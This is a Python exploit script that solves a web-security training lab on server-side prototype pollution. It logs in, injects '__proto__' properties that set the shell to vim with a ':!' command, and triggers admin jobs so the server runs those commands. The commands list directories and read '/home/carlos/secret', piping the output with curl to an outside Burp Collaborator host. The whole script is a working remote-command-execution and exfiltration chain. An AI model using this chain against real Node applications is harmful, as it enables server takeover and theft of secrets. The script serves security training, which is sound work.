# python prototype_pollution_solution_10.py -t https://0a9600b404ab3d368355481500f1008c.web-security-academy.net/ -u wiener -p peter -b gyi9kemw9psxu2j8hsjkflr6hxnobhz6.oastify.com --proxy http://127.0.0.1:8080

import httpx
import argparse
import re


class PrototypePollutionExploit:
    def __init__(self, target_url, username, password, burp_collaborator, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.burp_collaborator = burp_collaborator
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=True
        )

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    def login(self):
        res = self.session.get(f"{self.url}/login")
        csrf = self.extract_csrf_token(res.text)

        data = {
            "username": self.username,
            "password": self.password
        }
        if csrf:
            data["csrf"] = csrf

        res = self.session.post(
            f"{self.url}/login",
            json=data
        )
        return res

    def get_session_cookie(self):
        for cookie in self.session.cookies.jar:
            if cookie.name == "session":
                return cookie.value
        return None

    def change_address(self, prototype_payload=None):
        session_id = self.get_session_cookie()
        body = {
            "address_line_1": "Wiener HQ",
            "address_line_2": "One Wiener Way",
            "city": "Wienerville",
            "postcode": "BU1 1RP",
            "country": "UK",
            "sessionId": session_id
        }
        if prototype_payload:
            body["__proto__"] = prototype_payload

        res = self.session.post(
            f"{self.url}/my-account/change-address",
            json=body
        )
        return res

    def pollute_shell_input(self, command):
        payload = {
            "shell": "vim",
            "input": f":! {command}\n"
        }
        res = self.change_address(prototype_payload=payload)
        return res, "shell" in res.text and "input" in res.text

    def trigger_jobs(self, csrf):
        session_id = self.get_session_cookie()
        body = {
            "csrf": csrf,
            "sessionId": session_id,
            "tasks": ["db-cleanup", "fs-cleanup"]
        }
        res = self.session.post(
            f"{self.url}/admin/jobs",
            json=body
        )
        return res

    def get_admin_csrf(self):
        res = self.session.get(f"{self.url}/admin")
        return self.extract_csrf_token(res.text)

    def submit_solution(self, flag):
        print(f"\n[*] Step: Submit Solution")
        submit_url = f"{self.url}/submitSolution"
        submit_data = {'answer': flag}

        res = self.session.post(submit_url, data=submit_data)
        if res.status_code == 200:
            print("[+] Flag submitted")
        else:
            print("[-] Failed Submit Flag.")
        return res

    def check_solved(self):
        return "Congratulations, you solved the lab!" in self.session.get(f"{self.url}/").text


def main():
    parser = argparse.ArgumentParser(description="Lab: Exfiltrating sensitive data via server-side prototype pollution")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-b", "--burp-collaborator", required=True, help="Burp Collaborator hostname (e.g. xxx.oastify.com)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit = PrototypePollutionExploit(
        args.target, args.username, args.password, args.burp_collaborator, args.proxy
    )

    print("\n[*] STEP 1: Login as wiener")
    res = exploit.login()
    print(f"[*] Login → {res.status_code}")
    print(f"[*] Session cookie: {exploit.get_session_cookie()}")

    print("\n[*] STEP 2: Confirm prototype pollution via __proto__[test]=payload")
    res, reflected = exploit.pollute_shell_input("echo test")
    print(f"[*] Change address → {res.status_code}")
    print(f"[*] shell/input reflected: {reflected}")

    print("\n[*] STEP 3: Pollute shell=vim, input=:! ls -lia | curl -d @- <collaborator>")
    command = f"ls -lia | curl -d @- {exploit.burp_collaborator}"
    res, shell_reflected = exploit.pollute_shell_input(command)
    print(f"[*] Change address → {res.status_code}")
    print(f"[*] shell/input reflected: {shell_reflected}")

    print("\n[*] STEP 4: Get admin CSRF token")
    csrf = exploit.get_admin_csrf()
    print(f"[*] Admin CSRF: {csrf}")

    print("\n[*] STEP 5: Trigger admin jobs (execSync -> shell=vim -> input=curl)")
    res = exploit.trigger_jobs(csrf)
    print(f"[*] POST /admin/jobs → {res.status_code}")

    print("\n[*] STEP 6: Pollute shell=vim, input=:! cat /home/carlos/secret | curl -d @- <collaborator>")
    command = f"cat /home/carlos/secret | curl -d @- {exploit.burp_collaborator}"
    res, shell_reflected = exploit.pollute_shell_input(command)
    print(f"[*] Change address → {res.status_code}")
    print(f"[*] shell/input reflected: {shell_reflected}")

    print("\n[*] STEP 7: Trigger admin jobs again")
    res = exploit.trigger_jobs(csrf)
    print(f"[*] POST /admin/jobs → {res.status_code}")
    print(f"[*] Response: {res.text[:200]}")

    print("\n[*] STEP 8: Check Burp Collaborator for secret")
    print(f"[*] Check: {exploit.burp_collaborator}")
    print("[*] Secret will be in the POST body of the Collaborator interaction")

    print("\n[*] STEP 9: Enter secret from Burp Collaborator")
    flag = input("[?] Enter secret flag: ").strip()
    exploit.submit_solution(flag)

    print("\n[*] STEP 10: Check lab status")
    if exploit.check_solved():
        print("[+] Solved lab!")
    else:
        print("[!] check_solved() failed - likely no session cookie (expected)")
        print(f"    Open in browser: {exploit.url}")


if __name__ == "__main__":
    main()